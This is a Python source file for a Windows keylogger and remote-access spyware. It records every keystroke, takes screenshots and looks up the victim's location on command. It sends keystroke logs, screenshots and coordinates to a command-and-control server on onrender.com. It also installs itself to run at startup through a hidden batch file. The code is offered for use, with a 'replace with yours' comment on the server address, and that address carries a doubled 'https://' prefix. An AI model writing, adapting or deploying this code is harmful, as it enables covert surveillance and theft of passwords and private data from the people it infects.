import os
import sys
import time
import requests
import socket
import threading
from datetime import datetime
import pyautogui
from pynput.keyboard import Listener
import geocoder  # For IP-based location

"""
Required packages:
pip install requests pyautogui pynput geocoder
"""

# C2 server URL – replace with yours
C2_SERVER = "https://https://payload-dzit.onrender.com"
TEMP_DIR = os.path.join(os.path.expanduser("~"), "AppData", "Local", "Temp")
LOG_FILE = os.path.join(TEMP_DIR, "keystrokes.txt")
SCREENSHOT_PATH = os.path.join(TEMP_DIR, "screenshot.png")

# Ensure Temp dir exists
if not os.path.exists(TEMP_DIR):
    os.makedirs(TEMP_DIR)


# Thread lock for log file writes
log_lock = threading.Lock()

# Keylogger function
def log_keystroke(key):
    key = str(key).replace("'", "")
    if key == 'Key.enter':
        key = '\n'
    elif key == 'Key.space':
        key = ' '
    elif key == 'Key.backspace':
        key = '[BACKSPACE]'
    elif 'Key' in key:
        key = f'[{key.upper()}]'
    with log_lock:
        with open(LOG_FILE, 'a') as f:
            f.write(key)

def start_keylogger():
    with Listener(on_press=log_keystroke) as listener:
        listener.join()

def get_location():
    try:
        g = geocoder.ip('me')
        if g.ok:
            lat, lon = g.latlng
        else:
            response = requests.get("https://ipapi.co/json/")
            data = response.json()
            lat = data.get('latitude', 'Unknown')
            lon = data.get('longitude', 'Unknown')
        return lat, lon
    except Exception as e:
        print(f"Location error: {e}")
        return 'Unknown', 'Unknown'

def take_screenshot():
    try:
        screenshot = pyautogui.screenshot()
        screenshot.save(SCREENSHOT_PATH)
        with open(SCREENSHOT_PATH, 'rb') as f:
            requests.post(f"{C2_SERVER}/upload", files={'file': f})
    except Exception as e:
        print(f"Screenshot error: {e}")
    finally:
        if os.path.exists(SCREENSHOT_PATH):
            os.remove(SCREENSHOT_PATH)

def exfil_logs():
    if os.path.exists(LOG_FILE):
        try:
            with open(LOG_FILE, 'r') as f:
                logs = f.read()
            requests.post(f"{C2_SERVER}/logkeys", data={'logs': logs})
            open(LOG_FILE, 'w').close()  # Clear file
        except Exception as e:
            print(f"Exfil error: {e}")

def command_poller():
    last_exfil = datetime.now()
    while True:
        try:
            response = requests.get(f"{C2_SERVER}/command")
            command = response.text.strip()
            if command == "screenshot":
                take_screenshot()
            elif command == "location":
                lat, lon = get_location()
                requests.post(f"{C2_SERVER}/log", data={'lat': lat, 'lon': lon})

            # Exfil every 5 minutes
            if (datetime.now() - last_exfil).seconds >= 300:
                exfil_logs()
                last_exfil = datetime.now()

            time.sleep(60)  # Poll every minute
        except Exception as e:
            print(f"Poller error: {e}")
            time.sleep(60)  # Retry on error

def add_to_startup():
    try:
        startup_path = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
        script_path = os.path.abspath(__file__)
        bat_path = os.path.join(startup_path, 'payload.bat')
        python_exec = sys.executable.replace('python.exe', 'pythonw.exe') if sys.executable.endswith('python.exe') else sys.executable
        with open(bat_path, 'w') as bat:
            bat.write(f'@echo off\n"{python_exec}" "{script_path}"')
    except Exception as e:
        print(f"Startup error: {e}")

# Main
if __name__ == "__main__":
    import platform
    import sys
    if platform.system() != "Windows":
        print("This program only supports Windows.")
        sys.exit(1)
    try:
        win_ver = int(platform.release())
    except ValueError:
        win_ver = 0
    if win_ver < 8:
        print("This program requires Windows 8 or newer.")
        sys.exit(1)

    add_to_startup()

    # Send initial location
    lat, lon = get_location()
    try:
        requests.post(f"{C2_SERVER}/log", data={'lat': lat, 'lon': lon})
    except Exception as e:
        print(f"Initial location send error: {e}")

    # Start keylogger in thread
    keylogger_thread = threading.Thread(target=start_keylogger, daemon=True)
    keylogger_thread.start()

    # Start poller
    command_poller()